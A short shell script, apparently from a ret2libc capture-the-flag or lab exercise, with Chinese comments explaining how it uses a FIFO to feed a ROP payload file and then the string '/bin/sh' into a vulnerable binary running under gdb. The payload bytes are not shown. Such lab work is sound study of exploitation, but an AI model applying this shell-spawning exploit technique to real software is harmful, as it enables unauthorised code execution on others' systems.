#!/bin/sh
# 用 FIFO 分两次喂入 payload 和 "/bin/sh"：
# main 的 gets 先读第一行，ROP 中的 gets 再读第二行。
set -eu

FIFO=/tmp/ret2libc2_fifo
rm -f "$FIFO"
mkfifo "$FIFO"

(
    exec 3>"$FIFO"
    cat /tmp/ret2libc2_payload.bin >&3
    printf '\n' >&3
    sleep 0.3
    printf '/bin/sh\n' >&3
    sleep 2
    exec 3>&-
) &

exec gdb -q ./target/ret2libc2 -batch -x debug/check_flow.gdb
